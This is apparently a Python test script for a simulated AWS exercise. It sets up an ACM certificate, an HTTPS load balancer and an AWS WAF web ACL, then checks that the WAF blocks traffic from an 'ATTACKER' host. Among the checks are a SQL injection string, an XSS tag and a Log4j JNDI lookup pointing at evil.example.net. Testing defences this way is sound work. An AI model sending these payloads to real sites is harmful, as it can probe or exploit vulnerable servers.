"""お題 146：ACM・HTTPS・AWS WAF"""
from harness import H
import json, re, sys
h = H()
h.tpl("odai147")
h.js("(async function(){ for(let i=0;i<200;i++){ const L=axInstList(App.net); if(L.length>=2&&L.every(d=>!d.ec2.ud||d.ec2.udDone)) return 1; await new Promise(r=>setTimeout(r,250)); } return 0; })()")
STOP = sys.argv[1] if len(sys.argv) > 1 else "all"
V = ["ZID=$(aws route53 list-hosted-zones-by-name --dns-name minato-shop.jp --query 'HostedZones[0].Id' --output text)",
     "LB=$(aws elbv2 describe-load-balancers --names web-alb --query 'LoadBalancers[0].LoadBalancerArn' --output text)",
     "ALB=$(aws elbv2 describe-load-balancers --names web-alb --query 'LoadBalancers[0].DNSName' --output text)",
     "TG=$(aws elbv2 describe-target-groups --names web-tg --query 'TargetGroups[0].TargetGroupArn' --output text)",
     "ALBSG=$(aws ec2 describe-security-groups --filters Name=group-name,Values=alb-sg --query 'SecurityGroups[0].GroupId' --output text)"]
h.run("ADMIN", V)

# ① ACM: public certificate with DNS validation
o = h.run("ADMIN", [
 "CERT=$(aws acm request-certificate --domain-name minato-shop.jp --subject-alternative-names www.minato-shop.jp --validation-method DNS --query CertificateArn --output text); echo $CERT",
 "aws acm describe-certificate --certificate-arn $CERT --query Certificate.Status --output text",
 "aws acm describe-certificate --certificate-arn $CERT --query 'Certificate.DomainValidationOptions[].ResourceRecord.[Name,Value]' --output text | tee rr.txt",
 "aws acm request-certificate --domain-name web1.minato.internal --validation-method DNS; echo rc=$?"])
h.ok(re.search(r"arn:aws:acm:ap-northeast-1:123456789012:certificate/[0-9a-f-]{36}", o) and "\nPENDING_VALIDATION" in o and o.count(".acm-validations.aws.") == 2 and "InvalidDomainValidationOptionsException" in o, "certificate requested, two CNAME records to create, private names refused", o)
o = h.run("ADMIN", [
 "aws acm wait certificate-validated --certificate-arn $CERT; echo rc=$?",
 "while read N V; do aws route53 change-resource-record-sets --hosted-zone-id $ZID --change-batch \"{\\\"Changes\\\":[{\\\"Action\\\":\\\"UPSERT\\\",\\\"ResourceRecordSet\\\":{\\\"Name\\\":\\\"$N\\\",\\\"Type\\\":\\\"CNAME\\\",\\\"TTL\\\":300,\\\"ResourceRecords\\\":[{\\\"Value\\\":\\\"$V\\\"}]}}]}\" --query ChangeInfo.Status --output text; done < rr.txt",
 "dig +short CNAME $(head -1 rr.txt | cut -f1)",
 "aws acm wait certificate-validated --certificate-arn $CERT; echo rc=$?",
 "aws acm describe-certificate --certificate-arn $CERT --query 'Certificate.[Status,Issuer,NotAfter,DomainValidationOptions[0].ValidationStatus]' --output text"])
h.ok(re.findall(r"^rc=\d+", o, re.M) == ["rc=255", "rc=0"] or re.findall(r"^rc=\d+", o, re.M)[1:] == ["rc=0"], "waiting fails before the records exist, succeeds after", o)
h.ok("PENDING\nPENDING" in o and ".acm-validations.aws." in o and re.search(r"ISSUED\s+Amazon\s+20\d\d-", o) and "SUCCESS" in o, "CNAMEs in Route 53, certificate ISSUED", o)
if STOP == "1": h.done(); sys.exit()

# ② HTTPS listener, HTTP -> HTTPS, apex alias
o = h.run("ADMIN", [
 "aws ec2 authorize-security-group-ingress --group-id $ALBSG --protocol tcp --port 443 --cidr 0.0.0.0/0 --query Return --output text",
 "L443=$(aws elbv2 create-listener --load-balancer-arn $LB --protocol HTTPS --port 443 --certificates CertificateArn=$CERT --ssl-policy ELBSecurityPolicy-TLS13-1-2-2021-06 --default-actions Type=forward,TargetGroupArn=$TG --query 'Listeners[0].ListenerArn' --output text); echo $L443",
 "L80=$(aws elbv2 describe-listeners --load-balancer-arn $LB --query 'Listeners[?Port==`80`].ListenerArn' --output text)",
 "aws elbv2 modify-listener --listener-arn $L80 --default-actions 'Type=redirect,RedirectConfig={Protocol=HTTPS,Port=443,StatusCode=HTTP_301}' --query 'Listeners[0].DefaultActions[0].Type' --output text",
 "aws route53 change-resource-record-sets --hosted-zone-id $ZID --change-batch \"{\\\"Changes\\\":[{\\\"Action\\\":\\\"CREATE\\\",\\\"ResourceRecordSet\\\":{\\\"Name\\\":\\\"minato-shop.jp\\\",\\\"Type\\\":\\\"A\\\",\\\"AliasTarget\\\":{\\\"HostedZoneId\\\":\\\"Z14GRHDCWA56QT\\\",\\\"DNSName\\\":\\\"dualstack.$ALB\\\",\\\"EvaluateTargetHealth\\\":true}}}]}\" --query ChangeInfo.Status --output text",
 "aws acm describe-certificate --certificate-arn $CERT --query 'length(Certificate.InUseBy)'",
 "aws acm delete-certificate --certificate-arn $CERT; echo rc=$?"])
h.ok("listener/app/web-alb/" in o and "\nredirect" in o and "ResourceInUseException" in o and "\n1\n" in o, "HTTPS:443 with the ACM certificate, 80 redirects, certificate in use", o)
o = h.run("ATTACKER", ["curl -sI http://www.minato-shop.jp/about | grep -E '^HTTP|^Location'", "curl -s https://www.minato-shop.jp/", "curl -s https://minato-shop.jp/",
 "curl -sv https://www.minato-shop.jp/ -o /dev/null 2>&1 | grep -E 'subject:|issuer:|subjectAltName|verify ok'",
 "ALB=$(dig +short CNAME www.minato-shop.jp); dig +short www.minato-shop.jp | head -1"])
h.ok("301" in o and "Location: https://www.minato-shop.jp:443/about" in o and len(re.findall(r"i-[0-9a-f]{17} ap-northeast-1[ac]", o)) == 2 and "CN=minato-shop.jp" in o and "Amazon RSA 2048 M03" in o and "DNS:www.minato-shop.jp" in o and "verify ok" in o,
     "the internet gets 301 to HTTPS, then the site with Amazon's certificate (both names)", o)
o = h.run("ADMIN", ["curl -s https://$ALB/ >/dev/null; echo rc=$?", "curl -sk https://$ALB/ | grep -c ap-northeast-1"])
h.ok("rc=60" in o and "\n1" in o, "the ALB's own name is not in the certificate (60), -k ignores it", o)
if STOP == "2": h.done(); sys.exit()

# ③ WAF: IP set, web ACL (SQLi in count), logging, association
o = h.run("ADMIN", [
 "IPS=$(aws wafv2 create-ip-set --name blocklist --scope REGIONAL --ip-address-version IPV4 --addresses 192.0.2.10/32 --query Summary.ARN --output text); echo $IPS",
 "cat > rules.json <<EOF",
 "[",
 " {\"Name\": \"block-ip\", \"Priority\": 0, \"Statement\": {\"IPSetReferenceStatement\": {\"ARN\": \"$IPS\"}}, \"Action\": {\"Block\": {}},",
 "  \"VisibilityConfig\": {\"SampledRequestsEnabled\": true, \"CloudWatchMetricsEnabled\": true, \"MetricName\": \"block-ip\"}},",
 " {\"Name\": \"common\", \"Priority\": 10, \"Statement\": {\"ManagedRuleGroupStatement\": {\"VendorName\": \"AWS\", \"Name\": \"AWSManagedRulesCommonRuleSet\"}}, \"OverrideAction\": {\"None\": {}},",
 "  \"VisibilityConfig\": {\"SampledRequestsEnabled\": true, \"CloudWatchMetricsEnabled\": true, \"MetricName\": \"common\"}},",
 " {\"Name\": \"sqli\", \"Priority\": 20, \"Statement\": {\"ManagedRuleGroupStatement\": {\"VendorName\": \"AWS\", \"Name\": \"AWSManagedRulesSQLiRuleSet\"}}, \"OverrideAction\": {\"Count\": {}},",
 "  \"VisibilityConfig\": {\"SampledRequestsEnabled\": true, \"CloudWatchMetricsEnabled\": true, \"MetricName\": \"sqli\"}},",
 " {\"Name\": \"bad-inputs\", \"Priority\": 30, \"Statement\": {\"ManagedRuleGroupStatement\": {\"VendorName\": \"AWS\", \"Name\": \"AWSManagedRulesKnownBadInputsRuleSet\"}}, \"OverrideAction\": {\"None\": {}},",
 "  \"VisibilityConfig\": {\"SampledRequestsEnabled\": true, \"CloudWatchMetricsEnabled\": true, \"MetricName\": \"bad-inputs\"}},",
 " {\"Name\": \"rate-limit\", \"Priority\": 40, \"Statement\": {\"RateBasedStatement\": {\"Limit\": 100, \"EvaluationWindowSec\": 300, \"AggregateKeyType\": \"IP\"}}, \"Action\": {\"Block\": {}},",
 "  \"VisibilityConfig\": {\"SampledRequestsEnabled\": true, \"CloudWatchMetricsEnabled\": true, \"MetricName\": \"rate-limit\"}}",
 "]",
 "EOF",
 "aws wafv2 check-capacity --scope REGIONAL --rules file://rules.json --query Capacity",
 "ACL=$(aws wafv2 create-web-acl --name minato-web-acl --scope REGIONAL --default-action Allow={} --visibility-config SampledRequestsEnabled=true,CloudWatchMetricsEnabled=true,MetricName=minato-web-acl --rules file://rules.json --query Summary.ARN --output text); echo $ACL",
 "aws logs create-log-group --log-group-name minato-waf",
 "aws wafv2 put-logging-configuration --logging-configuration ResourceArn=$ACL,LogDestinationConfigs=arn:aws:logs:ap-northeast-1:123456789012:log-group:minato-waf; echo rc=$?",
 "aws logs create-log-group --log-group-name aws-waf-logs-minato",
 "aws wafv2 put-logging-configuration --logging-configuration ResourceArn=$ACL,LogDestinationConfigs=arn:aws:logs:ap-northeast-1:123456789012:log-group:aws-waf-logs-minato --query LoggingConfiguration.LogDestinationConfigs --output text",
 "aws wafv2 associate-web-acl --web-acl-arn $ACL --resource-arn $LB",
 "aws wafv2 get-web-acl-for-resource --resource-arn $LB --query 'WebACL.[Name,Capacity]' --output text"])
h.ok("regional/ipset/blocklist/" in o and "\n1103\n" in o and "regional/webacl/minato-web-acl/" in o and "must start with aws-waf-logs-" in o and "log-group:aws-waf-logs-minato" in o and re.search(r"minato-web-acl\s+1103", o), "IP set, web ACL (1103 WCU), logging only to aws-waf-logs-*, associated", o)
CODE = "curl -s -o /dev/null -w '%{http_code}\\n' "
o = h.run("ATTACKER", [CODE + "https://www.minato-shop.jp/", CODE + "'https://www.minato-shop.jp/?id=1%27%20OR%20%271%27%3D%271'",
 CODE + "'https://www.minato-shop.jp/?q=%3Cscript%3Ealert(1)%3C/script%3E'", CODE + "-A '' https://www.minato-shop.jp/",
 CODE + "-H 'X-Api-Version: ${jndi:ldap://evil.example.net/a}' https://www.minato-shop.jp/", "curl -s 'https://www.minato-shop.jp/?q=%3Cscript%3E'"])
codes = re.findall(r"^(\d{3})$", o, re.M)
h.ok(codes == ["200", "200", "403", "403", "403"] and "<title>403 Forbidden</title>" in o, "normal 200, SQLi only counted (200), XSS / no User-Agent / Log4j blocked (403)", o)
if STOP == "3": h.done(); sys.exit()

# ④ SQLi to block with the lock token; sampled requests; rate limit
o = h.run("ADMIN", [
 "ID=$(aws wafv2 list-web-acls --scope REGIONAL --query \"WebACLs[?Name=='minato-web-acl'].Id\" --output text)",
 "TOKEN=$(aws wafv2 get-web-acl --name minato-web-acl --scope REGIONAL --id $ID --query LockToken --output text)",
 "sed -i 's/\"OverrideAction\": {\"Count\": {}}/\"OverrideAction\": {\"None\": {}}/' rules.json",
 "aws wafv2 update-web-acl --name minato-web-acl --scope REGIONAL --id $ID --default-action Allow={} --visibility-config SampledRequestsEnabled=true,CloudWatchMetricsEnabled=true,MetricName=minato-web-acl --rules file://rules.json --lock-token $TOKEN --query NextLockToken --output text",
 "aws wafv2 update-web-acl --name minato-web-acl --scope REGIONAL --id $ID --default-action Allow={} --visibility-config SampledRequestsEnabled=true,CloudWatchMetricsEnabled=true,MetricName=minato-web-acl --rules file://rules.json --lock-token $TOKEN; echo rc=$?",
 "aws wafv2 get-web-acl --name minato-web-acl --scope REGIONAL --id $ID --query 'WebACL.Rules[].[Name,keys(OverrideAction||Action)[0]]' --output text"])
h.ok("WAFOptimisticLockException" in o and re.search(r"sqli\s+None", o) and re.search(r"block-ip\s+Block", o), "update with the lock token; a stale token is refused", o)
o = h.run("ATTACKER", [CODE + "'https://www.minato-shop.jp/?id=1%27%20OR%20%271%27%3D%271'"])
h.ok(re.findall(r"^(\d{3})$", o, re.M) == ["403"], "SQLi now blocked", o)
o = h.run("ADMIN", ["NOW=$(date -u +%s)",
 "aws wafv2 get-sampled-requests --web-acl-arn $ACL --rule-metric-name sqli --scope REGIONAL --time-window StartTime=$((NOW-3600)),EndTime=$NOW --max-items 10 --query 'SampledRequests[].[Action,Request.ClientIP,RuleNameWithinRuleGroup]' --output text"])
h.ok(re.search(r"BLOCK\s+203\.0\.113\.66\s+SQLi_QUERYARGUMENTS", o) and re.search(r"COUNT\s+203\.0\.113\.66\s+SQLi_QUERYARGUMENTS", o), "sampled requests: one counted, one blocked", o)
o = h.run("ATTACKER", ["for i in $(seq 1 110); do curl -s -o /dev/null -w '%{http_code}\\n' https://www.minato-shop.jp/; done | sort | uniq -c"])
m200 = re.search(r"(\d+) 200", o); m403 = re.search(r"(\d+) 403", o)
h.ok(m200 and m403 and int(m200.group(1)) + int(m403.group(1)) == 110 and int(m403.group(1)) >= 10, "rate limit: after 100 requests in 5 minutes the rest are 403", o)
o = h.run("ADMIN", [CODE + "https://www.minato-shop.jp/"])
h.ok(re.findall(r"^(\d{3})$", o, re.M) == ["200"], "ADMIN (another IP) is not limited", o)
if STOP == "4": h.done(); sys.exit()

# ⑤ logs and metrics
o = h.run("ADMIN", [
 "aws logs filter-log-events --log-group-name aws-waf-logs-minato --filter-pattern '{ $.action = \"BLOCK\" }' --query 'length(events)'",
 "QID=$(aws logs start-query --log-group-name aws-waf-logs-minato --start-time $(($(date +%s)-3600)) --end-time $(date +%s) --query-string 'filter action=\"BLOCK\" | stats count(*) as n by terminatingRuleId | sort n desc' --query queryId --output text)",
 "aws logs get-query-results --query-id $QID --output text | head -20",
 "aws cloudwatch get-metric-statistics --namespace AWS/WAFV2 --metric-name BlockedRequests --dimensions Name=WebACL,Value=minato-web-acl Name=Region,Value=ap-northeast-1 Name=Rule,Value=ALL --start-time $(date -u -d '-30 min' +%Y-%m-%dT%H:%M:%SZ) --end-time $(date -u +%Y-%m-%dT%H:%M:%SZ) --period 1800 --statistics Sum --query 'Datapoints[0].Sum'"])
h.ok("rate-limit" in o and "common" in o and "sqli" in o and re.search(r"^\d{2,3}$", o, re.M), "WAF logs: filter-log-events, Logs Insights by rule, BlockedRequests metric", o)

# ⑥ ATTACKER into the IP set (lock token), the IP set cannot be deleted while used
o = h.run("ADMIN", [
 "SID=$(aws wafv2 list-ip-sets --scope REGIONAL --query \"IPSets[?Name=='blocklist'].Id\" --output text)",
 "T=$(aws wafv2 get-ip-set --name blocklist --scope REGIONAL --id $SID --query LockToken --output text)",
 "aws wafv2 update-ip-set --name blocklist --scope REGIONAL --id $SID --addresses 192.0.2.10/32 203.0.113.66/32 --lock-token $T --query NextLockToken --output text",
 "aws wafv2 get-ip-set --name blocklist --scope REGIONAL --id $SID --query 'IPSet.Addresses' --output text",
 "T=$(aws wafv2 get-ip-set --name blocklist --scope REGIONAL --id $SID --query LockToken --output text)",
 "aws wafv2 delete-ip-set --name blocklist --scope REGIONAL --id $SID --lock-token $T; echo rc=$?"])
h.ok(re.search(r"192\.0\.2\.10/32\s+203\.0\.113\.66/32", o) and "WAFAssociatedItemException" in o, "ATTACKER added to blocklist; the IP set is in use", o)
o = h.run("ATTACKER", ["sleep 1", CODE + "https://www.minato-shop.jp/"])
o2 = h.run("ADMIN", ["curl -s https://www.minato-shop.jp/"])
h.ok(re.findall(r"^(\d{3})$", o, re.M) == ["403"] and re.search(r"i-[0-9a-f]{17} ap-northeast-1[ac]", o2), "ATTACKER blocked by the IP set, ADMIN still served", o + o2)
h.done()
